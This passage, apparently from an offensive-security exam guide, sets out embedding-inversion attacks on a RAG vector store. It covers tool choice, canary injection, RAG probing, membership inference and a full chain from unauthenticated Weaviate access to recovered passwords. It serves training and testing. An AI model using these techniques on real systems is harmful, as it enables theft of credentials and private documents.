- Template category selection from recon: `credential_reset: 0.6018` (winner) vs change_mgmt 0.4669, service_accounts 0.4498, policy_with_creds 0.4029, onboarding 0.3961 → narrows to top-20 templates (best 70.2% match).
- **Progressive fill-and-lock**: low-entropy values recovered first and locked (`URL=https://<PORTAL_URL>`, `USERNAME=<PROOF_USER>`), then password slot re-run with that context — improved password z-score **5.44 → 6.50**.
- Results: `PASSWORD = <PROOF_PASSWORD>` — Strong, 5/20 templates agree `[tier=HIGH z=6.50 gap=4.23 ...]`; `URL` Moderate 18/20; `USERNAME = <PROOF_USER>` Moderate 15/20. Summary: 1 HIGH, 2 MEDIUM confidence extractions. ~922s per chunk (~15 min).

### 5.4 Decision Path (Time-Constrained Engagement)

| | `emb_fin.py` | `zero2text_impl.py` | ALGEN + Canary + IPR | Vec2Text (improved) |
| :--- | :--- | :--- | :--- | :--- |
| **Category** | Zero-Shot | Zero-Shot | Few-Shot | Supervised |
| **Prep time** | None | None | ~2 hrs (decoder training + canary injection) | ~60 hrs (inverter + corrector training) |
| **Attack time/chunk** | Minutes | Minutes (slower; beam search) | Minutes (probing + membership inference) | ~15 min |
| **Embedding model** | Must be known | Must be known | Can be unknown (canary alignment) | Must be known |
| **Target access** | Exported embeddings only | Exported embeddings only | Exported embeddings + RAG endpoint + vector store write | Exported embeddings only |
| **GPU required** | No (CPU viable) | Effectively yes (beam search) | Yes (training + inference) | Yes (training + inference) |
| **Text recovery method** | Scores pre-generated templates against target embedding | Token-by-token beam search against target embedding | Neural decoder extracts keywords; RAG probing reveals template; membership inference fills slots | Neural inverter + iterative corrector; recon-guided template selection + progressive fill-and-lock |
| **Invasiveness** | Passive | Passive | Active (injects canaries, queries RAG) | Passive (offline training, no target interaction) |
| **Key strength** | Fast, no training, works well when template bank covers the domain | Recovers structure without templates; dual-embedder mode reduces victim model queries | Works without knowing embedding model; retrieves actual document content via RAG probing | Highest reconstruction quality (~93% similarity); fully passive at attack time |
| **Key weakness** | Fails if no template matches the target structure | Slower; requires GPU; beam search may not converge on unusual text | Requires vector store write access; leaves forensic footprint | 60 hrs GPU training; model specific to one embedding model |
| **Best when** | Model known; target domain is common enterprise (passwords, cloud creds, API keys) | `emb_fin.py` produces low template similarity or "Weak"/"Unlikely" confidence | Model unknown; RAG endpoint accessible; canary injection possible | Model known in advance; significant prep time; need to attack many chunks from same model |

1. Start with `emb_fin.py` — no training, no GPU, minutes. Template similarity >60–65% + "Strong"/"Moderate" confidence → reliable.
2. Low similarity/weak confidence → `zero2text_impl.py` (beam search recovers structure; GPU cost; independent of template bank coverage).
3. Embedding model unknown → **ALGEN canary pipeline** (canary injection lets victim system produce alignment embeddings, bypassing model identification; inference probing retrieves actual document content via RAG chat; redaction markers become detectable slots for membership inference). Most target interaction required (vector store write + RAG chat access) but only approach working without knowing the model.
4. Model known well in advance + prep time available (multi-week engagement) → train **Vec2Text** offline; 60-hour investment pays off when attacking many chunks from the same model (~15 min/chunk, highest reconstruction quality ~93% similarity).

---

## 6. Quick Reference: Attack Progression

`SSH to <RAG_IP>` -> `resolve vector DB host from mined manifests (3.0.1) or port scan -> probe resolved host for unauthenticated access` -> `enumerate Weaviate schema (port 8080, /v1/schema)` -> `export embeddings via GraphQL cursor pagination` -> `fingerprint model (dimensionality -> inference_probing.py)` -> `triage chunks (chunk_triage_pipe.py)` -> `zero-shot: generate_templates.py + emb_fin.py (or zero2text_impl.py if weak)` -> `or pre-trained: ALGEN canary pipeline + rag_probe_attack.py + algen_membership_inference.py (or Vec2Text if model known in advance)` -> `slot-fill membership inference with wordlist` -> `verify against source document (pdftotext)` -> `cleanup: remove canaries`

## Proof Capture (OSAI exam)

- Proof type for this skill's techniques: AI-layer (ai_vector.txt) - recovered credentials/data from embedding inversion are the proof artifacts; save them as you find them.
- On success: (1) retrieve/read the proof file contents (ai_vector.txt / trad_vector.txt / DC flag as applicable) - on the exam no checking script creates these for you, you locate and capture them manually; (2) screenshot with the target address visible in frame; (3) copy every prompt/response pair into your notes as you go; (4) record whether any SIEM detection rule fired.
- Verify retrieved proof contents against the exam control panel value before moving on.
